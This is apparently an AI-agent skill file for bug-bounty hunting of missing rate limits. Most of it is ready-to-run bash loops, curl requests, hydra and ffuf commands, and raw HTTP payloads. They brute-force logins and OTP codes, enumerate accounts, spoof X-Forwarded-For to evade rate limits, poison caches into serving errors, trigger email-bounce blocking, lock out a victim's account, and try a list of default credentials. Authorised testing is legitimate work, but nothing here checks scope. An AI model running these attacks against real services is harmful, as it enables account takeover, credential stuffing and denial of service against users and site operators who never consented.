---
name: hunt-brute-force
description: Hunt Missing/Weak Rate Limiting — login brute force, OTP/2FA brute force (10^6), credential stuffing, username/email enumeration via error differences or timing, weak password policy, missing CAPTCHA, IP-based rate limit bypass via X-Forwarded-For, ReDoS. Medium to Critical depending on target.
sources: hackerone_public, github
---
> ## READ COMPLETENESS (MANDATORY)
> This file may exceed the ~50 KB reader limit and be shown truncated.
> If the content below stops abruptly (or you cannot see the END-OF-SKILL
> marker at the bottom), continue reading from the cutoff via `offset`/`limit`
> until you reach that marker. Never test/payload/report before you have seen it.


# HUNT-BRUTE-FORCE — Rate Limiting / Brute Force / Enumeration

## Crown Jewel Targets

OTP brute force (6-digit = 1,000,000 combinations) without rate limit = Critical ATO bypass.

**Highest-value chains:**
- **OTP brute force → MFA bypass → ATO** — no rate limit on /verify-otp, brute 000000-999999
- **Password reset token brute** — short/predictable tokens without expiry + no rate limit → ATO
- **Username enumeration → targeted credential stuffing** — different responses for valid/invalid + breach data
- **Coupon code brute** — no rate limit on discount code validation → 100% discount
- **ReDoS** — attacker-controlled regex causes exponential CPU spike → DoS

---

## Step-by-Step Hunting Methodology

### Phase 1 — Login Rate Limit Test
```bash
# Test how many failed logins before lockout/captcha
for i in $(seq 1 20); do
  RESP=$(curl -s -X POST https://$TARGET/api/login \
    -H "Content-Type: application/json" \
    -d "{\"username\": \"test@$TARGET\", \"password\": \"wrong$i\"}" \
    -o /dev/null -w "%{http_code}")
  echo "Attempt $i: $RESP"
  sleep 0.2
done
# If all 20 return 401 without lockout/429 → missing rate limit
```

### Phase 2 — OTP / 2FA Brute Force
```bash
# Test OTP endpoint (6-digit codes)
# PRE-REQUISITE: valid session pending OTP verification
SESSION_COOKIE="pre-auth-session-after-first-factor"

# Test first 100 codes to confirm no lockout (don't go to 999999 — PoC only needs 100)
for CODE in $(seq -f "%06g" 0 100); do
  RESP=$(curl -s -X POST https://$TARGET/api/verify-otp \
    -H "Content-Type: application/json" \
    -H "Cookie: $SESSION_COOKIE" \
    -d "{\"otp\": \"$CODE\"}" \
    -o /dev/null -w "%{http_code}")
  echo "$CODE: $RESP"
  [ "$RESP" = "429" ] && { echo "Rate limit triggered at $CODE"; break; }
done
# If 100 attempts with no 429/lockout → PoC complete, stop here
```

### Phase 3 — Username Enumeration
```bash
# Login endpoint: compare response for valid vs invalid username
VALID_USER="known-user@$TARGET"
INVALID_USER="definitely-not-real-xyz123@$TARGET"

RESP_VALID=$(curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d "{\"email\": \"$VALID_USER\", \"password\": \"wrongpassword\"}")
RESP_INVALID=$(curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d "{\"email\": \"$INVALID_USER\", \"password\": \"wrongpassword\"}")

echo "Valid user: $RESP_VALID"
echo "Invalid user: $RESP_INVALID"
# Different messages → username enumeration

# Password reset endpoint enumeration
curl -s -X POST https://$TARGET/forgot-password \
  -d "email=$VALID_USER" | grep -i "sent\|exist\|not found\|registered"
curl -s -X POST https://$TARGET/forgot-password \
  -d "email=$INVALID_USER" | grep -i "sent\|exist\|not found\|registered"

# Registration endpoint
curl -s -X POST https://$TARGET/api/register \
  -d "email=$VALID_USER" | grep -i "exist\|taken\|already"
```

### Phase 4 — IP Rotation Bypass
```bash
# Rate limits are often per-IP — test header-based bypass
for i in $(seq 1 30); do
  RAND_IP="$(shuf -i 1-254 -n1).$(shuf -i 1-254 -n1).$(shuf -i 1-254 -n1).1"
  RESP=$(curl -s -X POST https://$TARGET/api/login \
    -H "X-Forwarded-For: $RAND_IP" \
    -H "X-Real-IP: $RAND_IP" \
    -H "Content-Type: application/json" \
    -d "{\"email\": \"test@$TARGET\", \"password\": \"wrong$i\"}" \
    -o /dev/null -w "%{http_code}")
  echo "Attempt $i (IP: $RAND_IP): $RESP"
done
```

### Phase 5 — Password Reset Token Entropy
```bash
# Collect 5 reset tokens for the same account and analyze
# (Use your own test account only)
for i in $(seq 1 5); do
  curl -s -X POST https://$TARGET/forgot-password \
    -d "email=your-test@email.com"
  # Check email, record token
  sleep 2
done
# Look for: sequential patterns, short length (<32 chars), predictable format
```

### Phase 6a — Application-Level DoS Patterns

**Cookie Bomb:** Check if the server reflects input into cookies without size limits.
```
https://target.com/index.php?param1=xxxxxxxxxxxxxx
```
If a cookie is set with the long value, the server may be vulnerable to cookie-based DoS.

**Long String DoS:** Profile fields (username, address, profile picture name) accepted without length limits can cause search crashes or 500 errors when looked up by other users.

**Pixel/Frame Flood (Image DoS):** Upload images with extremely large dimensions or GIFs with excessive frames. Also check image-resize params:
```
https://target.com/img/vulnerable.jpg?width=99999999999&height=99999999999
```

**Accept-Encoding Manipulation:**
```
Accept-Encoding: gzip, gzip, deflate, br, br
```
Duplicate encoding values can trigger excessive resource consumption.

**CPDoS (Cache Poisoned DoS):** Exploit differences between cache-server and origin-server parsing.
- **HHO (HTTP Header Oversize):** Send a header too large for the origin but within cache limits → origin returns 400, cache serves the error to all users.
```
GET /index.html HTTP/1.1
Host: victim.com
X-Oversized-Header-1: <very large value>
```
- **HMC (HTTP Meta Character):** Inject meta characters (CR/LF/bell) into request headers that the cache accepts but the origin rejects → 400 cached.
```
GET /index.html HTTP /1.1
Host: victim.com
X-Meta-Malicious-Header: \r\n
```
- **HMO (HTTP Method Override):** Use X-HTTP-Method-Override to send a method the cache allows but the origin rejects → 404 cached.
```
GET /index.php HTTP/1.1
Host: victim.com
X-HTTP-Method-Override: POST
```
- **X-Forwarded-Port / X-Forwarded-Host:** Inject non-standard port/host values that the cache processes but the origin rejects → cached error page.

**Email Bounce DoS:** If the app has invite functionality, send invites to invalid email addresses to trigger hard bounces. Exceed the email provider's hard bounce limit (HubSpot: 5%, AWS SES: 2-5%) → email provider blocks the entire domain, all outbound emails fail.

**Permanent Account Lockout:** Repeated failed login attempts can permanently lock a victim's account. Test with:
```bash
for i in $(seq 1 20); do
  curl -s -X POST https://$TARGET/api/login \
    -d "email=victim@target.com&password=wrong$i"
done
```
If the account gets permanently blocked (not temporary), it's a P2. Ensure no CAPTCHA on login and that old sessions expire after blocking.

### Phase 6b — Weak Password Policy

Check password policies on registration, password reset, and password change:
- Can you use a password same as email address?
- Can you use the username as password?
- Can you use weak passwords (123456, 111111, abcabc, qwerty123)?
- Is there a maximum password length (causes long password DoS)?
- Password reset and change pages often have weaker policies than registration.

### Phase 6c — Default Credentials

Test common default credentials on admin panels, dashboards, and service interfaces:
```bash
# Common defaults to test
admin:admin
admin:password
admin:123456
admin:admin123
root:root
root:admin
root:toor
administrator:administrator
administrator:password
user:user
guest:guest
test:test
demo:demo

# Automation
hydra -L users.txt -P defaults.txt $TARGET http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"
```

Common services with known defaults:
- Jenkins: admin/admin (or X-Jenkins header version lookup)
- Grafana: admin/admin
- Confluence/Jira: admin/admin
- MongoDB: no auth by default
- Redis: no auth by default
- Elasticsearch: no auth by default
- Kubernetes dashboard: token or kubeconfig
- AWS/Azure/GCP metadata: no auth on instance metadata endpoints

### Phase 6 — ReDoS Detection
```bash
# Test search / validation endpoints with catastrophic regex input
for LEN in 10 20 30 40 50; do
  INPUT=$(python3 -c "print('a'*$LEN + '!')")
  TIME=$(curl -s -o /dev/null -w "%{time_total}" \
    "https://$TARGET/search?q=$INPUT")
  echo "Length $LEN: ${TIME}s"
done
# If time grows exponentially → ReDoS confirmed
# Exponential: 10→0.1s, 20→0.3s, 30→1.2s, 40→5.8s
```

---

## Automation
```bash
# ffuf for OTP brute
ffuf -u https://$TARGET/api/verify-otp \
  -X POST \
  -H "Content-Type: application/json" \
  -H "Cookie: session=SESSION" \
  -d '{"otp": "FUZZ"}' \
  -w <(seq -f "%06g" 0 100) \
  -mc 200

# hydra for login
hydra -l admin@target.com -P ~/wordlists/top-1000.txt $TARGET \
  http-post-form "/api/login:email=^USER^&password=^PASS^:Invalid"

```

---

## Chain Table

| Finding | Chain to | Impact |
|---------|----------|--------|
| No rate limit on OTP | MFA bypass → ATO | Critical |
| No rate limit on login + enum | Credential stuffing with breach data | High |
| IP bypass via X-Forwarded-For | Any brute force bypasses rate limit entirely | High |
| Password reset no expiry + brute | Token brute in time window | High |
| ReDoS on search | DoS targeting search servers | Medium |

---

## Validation

- ✅ OTP brute: 100 attempts submitted without lockout, response differs at valid code
- ✅ Enumeration: clearly different response for valid vs invalid accounts
- ✅ Rate limit bypass: X-Forwarded-For header rotation bypasses IP-based rate limit

**Severity:**
- No rate limit on OTP/MFA: High/Critical
- No rate limit on login + no lockout: Medium
- Username enumeration alone: Low-Medium
- ReDoS with meaningful server lag: Medium
- CVSS 3.1: High (7.4 AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L) — OTP/MFA rate limit bypass
- CVSS 3.1: Medium (5.3 AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N) — username enumeration
- CVSS 3.1: Medium (5.3 AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L) — ReDoS

## Auth Helper

For brute-force testing on login forms, use:
`openswarm-browser auth <url> --field username --field password --cookies save <file>`
This automates form-based login to establish a valid session before starting brute-force or rate-limit testing.

---

<!-- END-OF-SKILL v1.0 — If you cannot see this marker, you did NOT read the full file. Continue reading (offset/limit) until you reach it before any testing. -->


